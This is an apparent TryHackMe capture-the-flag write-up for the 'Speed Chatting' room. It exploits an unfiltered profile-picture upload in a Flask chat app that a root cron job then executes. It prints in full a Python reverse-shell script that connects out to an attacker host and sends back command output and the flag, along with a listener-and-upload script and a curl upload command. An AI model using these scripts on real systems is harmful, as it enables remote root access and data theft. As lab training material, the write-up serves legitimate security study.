# Speed Chatting — TryHackMe

**Platform:** TryHackMe · **Difficulty:** Easy · **Date:** 2026-11-30

## Summary
"LoveConnect - Speed Chatter" is a small Python/Flask dating-chat app exposed on port 5000. The profile-picture upload endpoint does no extension or content-type filtering, so an uploaded `.py` file lands in a directory that a **root-owned cron job executes every ~60 seconds**. Uploading a Python reverse shell therefore gives direct code execution as `root` — no privilege escalation step needed. The flag sits at `/opt/Speed_Chat/flag.txt`.

## Enumeration

Full TCP service scan:

```
nmap -sC -sV -T4 -oN speedchatting-nmap.txt TARGET
```

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)
5000/tcp open  http    Werkzeug httpd 3.1.5 (Python 3.10.12)
|_http-title: LoveConnect - Speed Chatter
|_http-server-header: Werkzeug/3.1.5 Python/3.10.12
```

Two services: SSH (no creds, dead end for now) and a Flask app on 5000. Pulling the app source and grepping the routes:

```
curl -s http://TARGET:5000/ -o sc_index.html
grep -oE "/(upload_profile_pic|api/[a-z_]+|uploads)[^\"' ]*" sc_index.html | sort -u
```

```
/api/messages
/api/send_message
/upload_profile_pic
/uploads/default.jpg
```

Key finding: `/upload_profile_pic` takes a `profile_pic` file and stores it at `/uploads/profile_<uuid>.<original_ext>` — the **original extension is kept and nothing is filtered**. On a Python backend that is the whole room.

## Foothold

Python backend + unrestricted upload = upload a `.py` reverse shell. Confirmed the self-exfil variant that sends `id`, hostname and the flag straight back to a listener on Kali.

Reverse-shell payload (`/tmp/revshell.py`):

```python
import socket,subprocess
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("KALI_IP",4444))
d=subprocess.run(["/bin/sh","-c","id; hostname; echo ---FLAG---; cat /opt/Speed_Chat/flag.txt 2>/dev/null; echo ---FIND---; find / -name flag.txt 2>/dev/null"],capture_output=True,text=True)
s.sendall((d.stdout+d.stderr).encode()); s.close()
```

Listener + upload + trigger (single foreground Python catcher — a backgrounded `nc` gets killed by the exec wrapper, so this binds/listens/accepts in the foreground and does the upload from a thread):

```python
import socket,subprocess,time,threading
srv=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
srv.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
srv.bind(("0.0.0.0",4444)); srv.listen(1); srv.settimeout(115)
def up():
    time.sleep(1)
    subprocess.run(["bash","-c","RESP=$(curl -s -F profile_pic=@/tmp/revshell.py http://TARGET:5000/upload_profile_pic); FN=$(echo \"$RESP\"|grep -o 'uploads/profile_[^\\x27]*'|head -1); echo \"uploaded: $FN\"; curl -s -o /dev/null http://TARGET:5000/$FN; echo triggered"])
threading.Thread(target=up,daemon=True).start()
print("listening on 4444 ...",flush=True)
c,a=srv.accept(); print("CONN from",a,flush=True)
c.settimeout(10); data=b""
try:
    while True:
        x=c.recv(4096)
        if not x: break
        data+=x
except Exception: pass
print("=== RECEIVED ==="); print(data.decode(errors="replace"))
```

Run it from a clean directory with an isolated interpreter (a stray `/tmp/enum.py` shadowed the stdlib on the first attempt — `python3 -I` fixes it):

```
rm -rf ~/novawork && mkdir -p ~/novawork && cd ~/novawork
# (write catch.py as above)
python3 -I catch.py
```

Within the window a root-owned cron picked up the uploaded `.py` and connected back:

```
listening on 4444 ...
CONN from ('TARGET', 43640)
=== RECEIVED ===
uid=0(root) gid=0(root) groups=0(root)
tryhackme-2204
---FLAG---
THM{REDACTED}---FIND---
/opt/Speed_Chat/flag.txt
```

The upload executes as `uid=0(root)` straight away, so there is no separate privilege-escalation stage.

> Note: a plain `GET` on the uploaded `/uploads/profile_<uuid>.py` only serves the raw source — it does **not** execute it. The execution comes from the server-side root cron that runs new `.py` files in the uploads directory roughly once a minute. Start the listener first, upload, then wait up to ~60s for the connect-back.

## Privilege escalation
None required — code execution is already `root` via the cron.

## Payloads & code
All payloads used are listed verbatim above:
- `revshell.py` — Python connect-back reverse shell that reads the flag.
- `catch.py` — foreground Python listener that also uploads and triggers.
- Upload one-liner: `curl -s -F 'profile_pic=@/tmp/revshell.py' http://TARGET:5000/upload_profile_pic`

## Flags / Answers
- flag (`/opt/Speed_Chat/flag.txt`): `THM{REDACTED}`

## Lessons
- On a Python/Flask backend, an unrestricted file upload beats SSTI / SQLi / XXE / path traversal every time — upload a `.py` reverse shell first; the other injection classes here just got escaped or served raw.
- A GET on an uploaded script serves source, not execution. Find the trigger (here a root cron) and wait for it rather than expecting the browser request to run it.
- Backgrounded `nc` listeners die under some exec wrappers — a single foreground Python socket listener is more robust, and running from a clean dir with `python3 -I` avoids stdlib-shadowing by stray local modules.
